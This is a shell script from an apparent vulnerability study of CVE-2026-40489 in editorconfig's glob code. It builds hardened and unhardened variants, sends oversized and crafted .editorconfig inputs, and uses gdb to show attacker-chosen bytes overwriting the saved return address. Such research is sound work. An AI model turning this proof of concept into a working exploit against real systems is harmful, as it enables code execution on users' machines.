#!/bin/sh
# 2026-11-30 depth experiment: does the CVE-2026-40489 write reach a
# control-flow word in optimized builds? Replays offline from the pinned
# parent source; never modifies pinned files. No network I/O.
set -u
ROOT=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
cd "$ROOT"
mkdir -p evidence/opt runs work

PASS=0
FAIL=0
check() {
    name=$1
    file=$2
    shift 2
    if grep -q -- "$1" "$file"; then
        PASS=$((PASS + 1))
        echo "PASS $name"
    else
        FAIL=$((FAIL + 1))
        echo "FAIL $name"
    fi
}
runopt() {
    name=$1
    bin=$2
    shift 2
    "$bin" "$@" > "evidence/opt/$name.out" 2>&1
    echo $? > "evidence/opt/$name.rc"
}

if [ ! -d work/src-vuln ]; then
    sh build-real.sh > runs/opt-build-base.log 2>&1 || { tail -30 runs/opt-build-base.log; exit 3; }
fi
if [ ! -f runs/case-attack.txt ]; then
    python3 harness/make-case.py "$ROOT/work/case-attack" 4096 > runs/case-attack.txt
fi
ATTACK=$(tail -1 runs/case-attack.txt)

# GCC 13.3 on this host injects -D_FORTIFY_SOURCE=3 at -O1+. -U_FORTIFY_SOURCE
# isolates the raw optimized stack layout from the distro hardening abort.
build_variant() {
    label=$1
    flags=$2
    cmake -S work/src-vuln -B "work/build-$label" -DCMAKE_BUILD_TYPE=Debug \
        -DCMAKE_C_FLAGS="$flags" > "work/cmake-$label.log" 2>&1
    cmake --build "work/build-$label" --target editorconfig_static -j4 >> "work/cmake-$label.log" 2>&1
    gcc -g $flags -I "work/build-$label/src/auto" -I work/src-vuln/include \
        -I work/src-vuln/src/lib -o "work/ecglob-$label" harness/ecglob_harness.c \
        "work/build-$label/lib/libeditorconfig_static.a" -lpcre2-8
    echo "BUILD_OK $label"
}
{
    build_variant vuln-o2 '-O2 -fno-stack-protector'
    build_variant vuln-o2-prot '-O2 -fstack-protector-strong'
    build_variant vuln-fortify '-O2 -D_FORTIFY_SOURCE=2 -fstack-protector-strong'
    build_variant vuln-o2-raw '-U_FORTIFY_SOURCE -O2 -fno-stack-protector'
    build_variant vuln-o2-prot-raw '-U_FORTIFY_SOURCE -O2 -fstack-protector-strong'
} > runs/opt-build.log 2>&1 || { tail -30 runs/opt-build.log; exit 4; }
for label in vuln-o2 vuln-o2-prot vuln-fortify vuln-o2-raw vuln-o2-prot-raw; do
    check "BUILD_$label" runs/opt-build.log "BUILD_OK $label"
done

# Boundary: raw -O2 at 8200 bytes does not yet reach a control word.
runopt raw-direct-8200 work/ecglob-vuln-o2-raw direct 8200 C
check RAW_8200_SURVIVES evidence/opt/raw-direct-8200.rc '^0$'
check RAW_8200_OUTPUT evidence/opt/raw-direct-8200.out 'DIRECT n=8200 byte=43 rc=-1'

# Raw -O2: chosen bytes reach the saved return address (offset +8264).
runopt raw-direct-8272 work/ecglob-vuln-o2-raw direct 8272 C
check RAW_DIRECT_CRASH evidence/opt/raw-direct-8272.rc '^139$'
gdb -q -batch -ex 'break ec_glob.c:101' -ex 'run direct 8272 C' \
    -ex 'p &l_pattern' -ex 'info frame' -ex 'x/16bx (char*)&l_pattern+8264' \
    --args work/ecglob-vuln-o2-raw direct 8272 C > evidence/opt/gdb-o2raw-direct.out 2>&1
check GDB_DIRECT_SAVED_RIP evidence/opt/gdb-o2raw-direct.out 'saved rip = 0x4343434343434343'

# Real public caller: .editorconfig section bytes (0x41) land at saved RIP.
runopt raw-file work/ecglob-vuln-o2-raw file "$ATTACK"
gdb -q -batch -ex 'break ec_glob.c:101' -ex "run file $ATTACK" \
    -ex 'p &l_pattern' -ex 'info frame' -ex 'x/8gx (char*)&l_pattern+8216' -ex 'bt 4' \
    --args work/ecglob-vuln-o2-raw file "$ATTACK" > evidence/opt/gdb-o2raw-file.out 2>&1
check RAW_FILE_CRASH evidence/opt/raw-file.rc '^139$'
check GDB_FILE_SAVED_RIP evidence/opt/gdb-o2raw-file.out 'saved rip = 0x4141414141414141'
check GDB_FILE_BT_CORRUPT evidence/opt/gdb-o2raw-file.out '0x4141414141414141 in ?? ()'

# Distro-hardened builds abort before any control-flow word is changed.
for label in vuln-o2 vuln-o2-prot vuln-fortify vuln-o2-prot-raw; do
    runopt "$label-direct" "work/ecglob-$label" direct 8272 C
    runopt "$label-file" "work/ecglob-$label" file "$ATTACK"
    check "${label}_DIRECT_ABORT" "evidence/opt/$label-direct.rc" '^134$'
    check "${label}_FILE_ABORT" "evidence/opt/$label-file.rc" '^134$'
done
check O2_FORTIFY_ABORT evidence/opt/vuln-o2-direct.out 'buffer overflow detected'
check O2_PROT_FORTIFY_ABORT evidence/opt/vuln-o2-prot-direct.out 'buffer overflow detected'
check EXPLICIT_FORTIFY_ABORT evidence/opt/vuln-fortify-direct.out 'buffer overflow detected'
check CANARY_ABORT evidence/opt/vuln-o2-prot-raw-direct.out 'stack smashing detected'

printf 'OPT_OK %s PASS / %s FAIL\n' "$PASS" "$FAIL" | tee runs/opt-summary.txt
sha256sum runs/opt-summary.txt | tee runs/opt-summary.sha256
[ "$FAIL" -eq 0 ]
